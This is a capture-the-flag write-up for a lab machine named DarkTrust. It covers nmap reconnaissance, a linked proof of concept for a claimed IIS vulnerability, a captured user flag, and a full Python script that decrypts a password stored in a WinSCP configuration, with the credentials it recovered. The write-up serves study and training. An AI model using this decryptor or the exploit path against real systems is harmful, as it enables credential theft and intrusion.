# DarkTrust

## Recon

```
ananthreddy@ananth-macbook Downloads % nmap -sV darktrust.htb
Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-11 21:19 +0530
Nmap scan report for darktrust.htb (10.129.7.180)
Host is up (0.31s latency).
Not shown: 998 filtered tcp ports (no-response)
PORT     STATE SERVICE       VERSION
443/tcp  open  ssl/https?
3389/tcp open  ms-wbt-server Microsoft Terminal Services
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows
```

### 443 - https

<img width="1470" height="837" alt="Screenshot 2026-12-11 at 21 33 15" src="https://github.com/user-attachments/assets/c39150e2-dd37-4764-b8a4-2b73a9d982d4" />

static website describing with no hidden directories or sub domains. no interactive fields like search field or site navigation options.

**response headers**

<img width="829" height="224" alt="Screenshot 2026-12-11 at 21 41 48" src="https://github.com/user-attachments/assets/0f80e203-928d-4a18-8bc2-6a9ca5cf89fb" />

<h4>x-powered-by: ASP.NET</h4>

**What is ASP.NET ?**

ASP - Active Server Pages

.NET - framework for creating dynamic web pages on windows. **Framework** is like a abstraction layer that handles our http requests
dynamically.

for example, if we build a LAMP stack website, we will be writing code for every logic like authorization but we can use framework that
contains pre written code that helps us to implement authorization with a single line of code using some function.

<img width="486" height="303" alt="Screenshot 2026-12-12 at 11 08 46" src="https://github.com/user-attachments/assets/9b2b0caa-ea38-4997-942d-56298e40c382" />

### NemesIIS  (CVE - 2026 - 142748)

**IIS - windows based Webserver.**

VBCodeGenerator, generates ```.vb``` files, files created from ```.aspx``` files so that the compiler will understand. compiler cannot understand ```.aspx``` files to create runtime ```.dll``` files after compiling.

VBCodeGenerator writes the destination of the file that it should store that ```.vb``` file.This is a user controlled field, attacker can
control these with http request that he send to the server.

<h6>POC</h6>

https://github.com/cleverg0d/NemesIIS-CVE-2026-142748/tree/main

<img width="494" height="123" alt="Screenshot 2026-12-12 at 11 52 11" src="https://github.com/user-attachments/assets/f9dc95bb-5fd3-420f-98e7-0861dced3f61" />

user :: svc_web

in /svc_web/Desktop/user.txt 

## User flag ::
```
fc5fe39506801086d51a4d2e3c51a564
```

<h6>C:\Program Files\WinSCP</h6>

in the directory C:\Program Files\WinSCP\winSCP.ini 

<img width="915" height="590" alt="Screenshot 2026-12-12 at 16 02 55" src="https://github.com/user-attachments/assets/5724cd28-2580-47f0-8209-e2f0008a0114" />


password reversing script ::(WinSCP algorithm)
```

def decrypt_byte(value):
    return (~(value ^ 0xA3)) & 0xFF


def decrypt_winscp(hex_password, username, hostname):
    data = bytes.fromhex(hex_password)

    # Decode header
    flag = decrypt_byte(data[0])

    if flag == 0xFF:
        version = decrypt_byte(data[1])

        if version == 0x00:
            length = decrypt_byte(data[2])
            offset = 3
        elif version == 0x02:
            length = (
                decrypt_byte(data[2]) << 8
            ) + decrypt_byte(data[3])
            offset = 4
        else:
            raise ValueError("Unsupported WinSCP password version")

        # Read and skip random shift
        shift = decrypt_byte(data[offset])
        offset += 1 + shift

        # Decode password data
        decoded = bytes(
            decrypt_byte(b)
            for b in data[offset:offset + length]
        )

        result = decoded.decode("utf-8")

        # WinSCP uses username + hostname as the key
        key = username + hostname

        if not result.startswith(key):
            raise ValueError("Username/hostname key mismatch")

        return result[len(key):]

    else:
        raise ValueError("Legacy password format requires separate handling")


hex_password = (
    "A35C7F5C2F3D2E3D34383F72383D2E37282E292F287234283E3914061B25313F10370D32126B7DE3D1E8D8816AF182FABE53"
)

password = decrypt_winscp(
    hex_password,
    "sarah",
    "dc.darktrust.htb"
)

print("[+] Recovered password:", password)
```

creds ::
```
username :: Sarah 
Password :: eHZGymcLkQnN7!
```


